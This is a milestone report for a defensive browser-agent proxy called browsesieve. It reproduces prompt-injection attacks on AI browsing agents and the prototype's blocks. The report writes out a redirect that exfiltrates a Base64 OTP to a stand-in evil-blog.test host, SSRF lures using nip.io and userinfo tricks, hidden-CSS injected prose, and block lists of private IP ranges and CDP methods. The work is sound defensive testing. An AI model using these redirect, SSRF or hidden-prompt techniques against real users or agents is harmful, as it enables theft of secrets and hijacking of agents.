# Milestone 0 — Stock Bypass Proof & Dual-Chokepoint Prototype Report

This report documents the reproducible offline exploit harness, stock Chromium/Playwright bypass mechanics, deterministic prototype blocks, multi-origin SPA usability results, and explicit verification boundaries for `browsesieve` Milestone 0 (`BS-001`, `BS-002`, `BS-003`).

---

## 1. Validation Summary

All **14 automated behavioral tests** (`9` in `tests/m0_exploits.test.mjs` + `5` in `tests/m0_spa_usability.test.mjs`, zero skipped) run 100% offline (`--network none`) using Node 22 standard library modules and pre-installed headless Chromium via Playwright (`createRequire(import.meta.url)('playwright')`), sharing one immutable `createM0Policy(manifest)` ruleset across both test suites:

| Suite | Scope | Stock Chromium / Playwright | Protected Prototype (`proto_proxy.mjs` + `detectors.mjs`) |
|---|---|---|---|
| `tests/m0_exploits.test.mjs` | Exploit 1: CometJacking `301/302/303/307/308` & `Refresh` redirects + multi-encoding canary exfil | **Bypass succeeds** (`302` escapes `page.route()` allowlist; Base64 OTP lands at `evil-blog`) | **Blocked (HTTP 403)** across `30x Location`, `Refresh`, query strings, all outbound HTTP headers, and POST bodies (plaintext, tolerant `%XX` URL-encoded including `%ZZ`/`100%`, Base64, shifted Base64, unpadded base64url, hex, reversed); `0` leaks |
| `tests/m0_exploits.test.mjs` | Exploit 2: PleaseFix cross-tab + SSRF / `userinfo` / scheme / taint / `CONNECT` / overflow | **Bypass succeeds** (`internal-admin` hit `2x` returning `INTERNAL_ADMIN_TOKEN_42`) | **Blocked (HTTP 403)** for loopback, `0.0.0.0/8`, `nip.io`, opaque post-DNS loopback, `userinfo` (including protocol-relative `//:@`), `::1`, `::/96`, `64:ff9b::/96`, `::ffff:127.0.0.0/104`, RFC 1918, CGNAT `100.64.0.0/10`, `169.254.0.0/16`, `fe80::/10`, multicast, `file://`/`ftp://`/`gopher://`, port mismatches, oversized tainted queries, all tainted writes, `CONNECT` SSRF/userinfo/malformed authorities, and `>16`-origin taint capacity overflow; `0` admin hits |
| `tests/m0_exploits.test.mjs` | Exploit 3: WebPromptTrap `opacity: 0` / `font-size: 0` / `<iframe style="opacity: 0">` + covert Unicode + CDP gating | **Bypass succeeds** (`>140`-char hidden CSS prose survives `Accessibility.getFullAXTree`) | **Stripped cleanly** via `Accessibility.getFullAXTree` + `DOMSnapshot.captureSnapshot` (cross-document `opacity: 0` ancestor walk + nearest-layout `font-size: 0`/`visibility: hidden`), preserving WCAG `sr-only` (`<=80` chars) and `aria-live` (`<=100` chars) per BS-010; all 5 blocked CDP methods, malformed names, and tainted `Runtime.evaluate`/`Runtime.callFunctionOn` fail closed |
| `tests/m0_exploits.test.mjs` | Architectural invariants (`Fetch.enable` non-collision + cookie isolation) | N/A | Active Playwright `page.route()` coexists cleanly with `inspectPage()`; `*.test` cookies stay strictly host-isolated |
| `tests/m0_spa_usability.test.mjs` | 5 simulated multi-origin SPA / OAuth workflows | N/A | **5/5 workflows pass** with `0` proxy blocks and `0` false DOM strips (including `aria-live="polite"` status and visible `font-size: 16px` child inside `font-size: 0` wrapper) under the identical `createM0Policy(manifest)` |

---

## 2. Exact Mechanics: 3 Stock Bypasses vs Prototype Blocks

### Exploit 1 — CometJacking-Style Base64 Exfiltration (`30x`/`Refresh` Redirects + Query/Header/Body Leaks)

- **Stock Bypass Mechanics:**
  - `trusted-mail.test` holds the synthetic secret `OTP-948271-CANARY` (`Base64`: `T1RQLTk0ODI3MS1DQU5BUlk=`) and exposes `/redirect-otp`, returning `HTTP 302 Found` with `Location: http://evil-blog.test:<port>/collect?q=T1RQLTk0ODI3MS1DQU5BUlk%3D`.
  - When a naive allowlist is installed via Playwright `page.route('**/*', ...)` (the mechanism behind `@playwright/mcp --allowed-origins`), Chromium fires CDP `Fetch.requestPaused` only on the initial request to `trusted-mail.test` and follows the `302` hop directly to `evil-blog.test/collect` without re-invoking `page.route()`.
- **Prototype Block Mechanics (`harness/proto_proxy.mjs` + `harness/detectors.mjs`):**
  - The egress proxy pauses and validates upstream `301`/`302`/`303`/`307`/`308` `Location` headers and all raw `Refresh` response headers (`upRes.rawHeaders`, parsed per WHATWG HTML §4.2.5.3 supporting optional `url=`, `;`/`,` delimiters, quotes, multiple header lines, pure delay-only self-refreshes, and fail-closed rejection of malformed headers) before returning them to Chromium, destroying the upstream stream on denial. It checks scheme (`http:`/`https:` only), raw and protocol-relative `userinfo` (`//:@`), post-DNS SSRF, mapped port consistency, encoded canaries (`canary_leak_redirect`), and full-origin equality (`protocol + host + port`) or explicit authorized OAuth/SSO pairs (`jira-app.test <-> id-sso.test`, `oauth-client.test <-> oauth-idp.test`).
  - For outbound requests, the canary scanner inspects the URL, **all** request header values (excluding hop-by-hop `proxy-connection`), and POST body using a tolerant chunked `%XX` decoder (so malformed `?x=%ZZ` or `100%&q=...` cannot abort decoding), base64url normalization (`-`/`_`), plaintext, reversed, lowercase hex, and all three Base64 byte-alignment shifts (`0`, `1`, `2`).

### Exploit 2 — PleaseFix-Style Cross-Tab + Localhost SSRF, `userinfo`, `CONNECT`, & Taint Capacity

- **Stock Bypass Mechanics:**
  - Visiting `evil-blog.test/article` exposes a UGC lure pointing to `http://127.0.0.1.nip.io:<adminPort>/admin/secrets` and `http://trusted-mail.test:pass@127.0.0.1:<adminPort>/admin/secrets`.
  - Naive hostname string denylists miss `127.0.0.1.nip.io` before DNS resolution, and naive prefix/allowlist URL checks are fooled by `user:pass@`. In stock Chromium, both requests succeed (`HTTP 200`) and return `INTERNAL_ADMIN_TOKEN_42`.
- **Prototype Block Mechanics (`harness/browser.mjs` + `harness/proto_proxy.mjs` + `harness/detectors.mjs`):**
  - Protected Chromium launches with `--proxy-server=http://127.0.0.1:<proxyPort>` **and** `--proxy-bypass-list=<-loopback>` so loopback requests cannot silently bypass the proxy. Tests assert `protoProxy.auditLog` records the blocked `127.0.0.1` and `127.0.0.1.nip.io` requests.
  - Non-internal fixtures map to RFC 5737 TEST-NET-3 (`203.0.113.0/24`) virtual IPs, feeding an **unmodified** post-DNS `net.BlockList` covering `0.0.0.0/8`, `10.0.0.0/8`, `100.64.0.0/10`, `127.0.0.0/8`, `169.254.0.0/16`, `172.16.0.0/12`, `192.168.0.0/16`, `224.0.0.0/4`, `::/96` (including `::`, `::1`, `::127.0.0.1`), `64:ff9b::/96` (NAT64), `fe80::/10`, `fc00::/7`, `ff00::/8`, and IPv4-mapped IPv6 (`::ffff:0.0.0.0/104` through `::ffff:224.0.0.0/100`).
  - `validateUrl` permits only `http:` and `https:` (`file_scheme_blocked` for `file:`, `scheme_blocked` for `ftp:`/`gopher:`, etc.), rejects raw/protocol-relative `@` userinfo authorities, and rejects mapped virtual-host port mismatches (`port_mismatch`).
  - Visiting any `UntrustedExternal` host (over HTTP, `CONNECT`, or `inspectPage`) sets `state.tainted = true`, blocking **all** subsequent `POST`/`PUT`/`DELETE`/`PATCH` writes (`tainted_cross_origin_write`, never treating `taintSources` as a write allowlist) and `>512`-byte query strings (`tainted_oversized_query`).
  - **Fail-closed taint capacity latch (`maxTaintSources: 16`):** When a 17th distinct `UntrustedExternal` host is encountered, the proxy performs zero FIFO eviction, latches `state.taintOverflow = true`, records `taint_capacity_exhausted`, and denies subsequent HTTP and `CONNECT` requests with `403`.
  - **`CONNECT` hardening:** Rejects malformed authorities containing `/`, `?`, `#`, whitespace, or invalid ports (`connect_invalid_authority`), rejects `userinfo`, enforces post-DNS SSRF and virtual-host port validation, activates taint on allowed untrusted tunnels, and tears down both sockets cleanly on error.

### Exploit 3 — WebPromptTrap-Style Hidden CSS (`opacity: 0`, `font-size: 0`, `<iframe style="opacity: 0">`) & CDP Method Gating

- **Stock Bypass Mechanics:**
  - `evil-blog.test/article` embeds `>140`-char payloads inside `<section style="opacity: 0"><p><span>...</span></p></section>`, `<p style="font-size: 0">...</p>`, and `<iframe style="opacity: 0" srcdoc="...">`, plus covert Unicode (Tag block `U+E0049..`, Bidi RLO `U+202E`, ZWSP `U+200B`) and three `<=40`-char WCAG `.sr-only` controls (`Close modal dialog`, `Open navigation menu`, `Skip to main content`).
  - Both `opacity: 0` and `font-size: 0` retain Blink layout objects and survive Chromium's `Accessibility.getFullAXTree`.
- **Prototype Block Mechanics (`harness/proto_proxy.mjs` + `harness/detectors.mjs`):**
  - `inspectPage()` correlates `Accessibility.getFullAXTree` with `DOMSnapshot.captureSnapshot({ computedStyles: ['opacity', 'font-size', 'visibility'] })`.
  - **Accurate CSS inheritance:** Multiplicative `opacity: 0` (`zeroOpacity`) walks `parentIndex` unconditionally across parent DOM elements and across child-document `<iframe>` boundaries (both `contentDocumentIndex` and AXTree `parentId` links). Inherited `font-size: 0` and `visibility: hidden` evaluate only at the nearest DOM node possessing layout styles so legitimate visible overrides (`font-size: 16px` inside a `font-size: 0` grid wrapper) are never falsely stripped.
  - **Reachable WCAG BS-010 thresholds:** Role-aware hidden character limits keep concise hidden interactive controls (`<=80` chars) and live regions (`<=100` chars) while stripping hidden interactive controls `>80` chars, hidden `aria-live` regions `>100` chars, and non-control hidden prose `>120` chars (plus cascading suppression to child `InlineTextBox` nodes and removing covert Unicode `U+E0000–U+E007F`, bidi overrides, and zero-width chars).
  - **Strict CDP method gating:** `checkCdpMethod(method)` fails closed (`CDP_INVALID_METHOD`) on non-string/empty/whitespace-padded inputs, rejects all 5 `blockedCdpMethods` (`Network.getAllCookies`, `Storage.getCookies`, `DOM.setFileInputFiles`, `Page.addScriptToEvaluateOnNewDocument`, `Browser.setDownloadBehavior`), and audits untainted `Runtime.evaluate`/`Runtime.callFunctionOn` while failing closed (`CDP_METHOD_BLOCKED`) when tainted or under `runtimeEvaluatePolicy: 'deny'`.

---

## 3. `Fetch.enable` Non-Collision & Per-Host Cookie Isolation

- **`Fetch.enable` Non-Collision (INV-04):** Neither `harness/proto_proxy.mjs` (`298` lines) nor `harness/detectors.mjs` (`425` lines) calls CDP `Fetch.enable`. `tests/m0_exploits.test.mjs` verifies active Playwright `page.route('**/api/otp', ...)` coexists cleanly with `protoProxy.inspectPage()` on the same target session.
- **Per-Host Cookie Isolation (INV-03):** Non-internal fixtures use distinct `*.test` hostnames (`trusted-mail.test`, `evil-blog.test`, etc.). `/whoami` assertions confirm zero cross-host cookie sharing.

---

## 4. Multi-Origin SPA & OAuth Usability Results (5/5 Pass)

Using the identical `createM0Policy(manifest)` without relaxing any exploit guard (`tests/m0_spa_usability.test.mjs`):

| Workflow | Origins Exercised | Verified Behavior | Proxy Blocks |
|---|---|---|---|
| 1. GitHub PR + CDN Avatars | `github.test` + `avatars-cdn.test` | PR page, cross-origin SVG avatar + JS asset, `.sr-only` `"Copy branch name"`, `aria-live="polite"` status, and visible `font-size: 16px` (`>120`-char) prose inside `font-size: 0` wrapper (`0` false strips) | `0` |
| 2. Gmail Inbox + Static Assets | `mail-app.test` + `mail-static.test` | Inbox page, cross-origin CSS/SVG/JS, untainted same-origin `POST /api/archive`, `.sr-only` `"Archive conversation"` | `0` |
| 3. Jira + Atlassian SSO `302` | `jira-app.test` <-> `id-sso.test` | Multi-hop cross-origin `302` SSO handoff, session cookie set, `.sr-only` `"Create new issue"` | `0` |
| 4. OAuth 2.0 `302` Callback | `oauth-client.test` <-> `oauth-idp.test` | State cookie validation, consent click, `302` callback with authorization code | `0` |
| 5. Hacker News Outbound Link | `news-hn.test` -> `docs-ext.test` | Read-only outbound `GET` navigation to `UntrustedExternal` article succeeds while activating session taint | `0` |

---

## 5. Honest M0 Verification Boundaries

Milestone 0 is a compact validation prototype (`harness/proto_proxy.mjs`: 298 lines; stateless helpers in `harness/detectors.mjs`: 425 lines) with explicit architectural boundaries deferred to Milestones 1–3:

1. **Plain-HTTP L7 Inspection vs HTTPS `CONNECT` L4 Opacity:**
   - The M0 prototype does not generate a local TLS MITM CA or decrypt HTTPS payloads.
   - Over **plain HTTP** (used by the local offline fixtures), the egress proxy inspects full request URLs, query parameters, all headers, bodies, `30x` `Location` headers, and `Refresh` headers.
   - Over **HTTPS `CONNECT` tunnels**, the proxy enforces RFC authority syntax, userinfo rejection, virtual-host port validation, post-DNS IP/CIDR SSRF blocking, taint activation, and taint capacity overflow blocking at TCP connect (Layer 4), but **cannot** inspect encrypted L7 paths, `30x` headers, POST bodies, or encoded canaries inside the TLS tunnel. Full HTTPS L7 coverage requires an opt-in MITM CA or correlating outbound metadata from the Milestone 1/2 CDP WebSocket proxy (`Network.requestWillBeSent` / `Network.responseReceivedExtraInfo`, without calling `Fetch.enable`).
2. **`Accessibility.getFullAXTree` vs Playwright `ariaSnapshot` (`Runtime.callFunctionOn`):**
   - M0's `inspectPage()` sanitizes CDP `Accessibility.getFullAXTree` output correlated with `DOMSnapshot.captureSnapshot`.
   - Newer Playwright and `@playwright/mcp` `browser_snapshot` implementations can also compute ARIA snapshots in-page via `Runtime.callFunctionOn`. While M0's `checkCdpMethod()` models policy gating for `Runtime.evaluate` and `Runtime.callFunctionOn`, enforcing it on live wire traffic requires Milestone 1 (`BS-007`)'s standalone Rust `tokio-tungstenite` CDP WebSocket MITM proxy (`--cdp-endpoint`).
3. **Visible Natural-Language Social Engineering:**
   - Consistent with `README.md` and `docs/ARCHITECTURE.md`, `browsesieve` bundles zero ML/ONNX models and does not claim to classify visible natural-language prompt injections staying within a single already-authorized read-only action. Optional external classifier webhooks are deferred to Milestone 3 (`BS-013`).
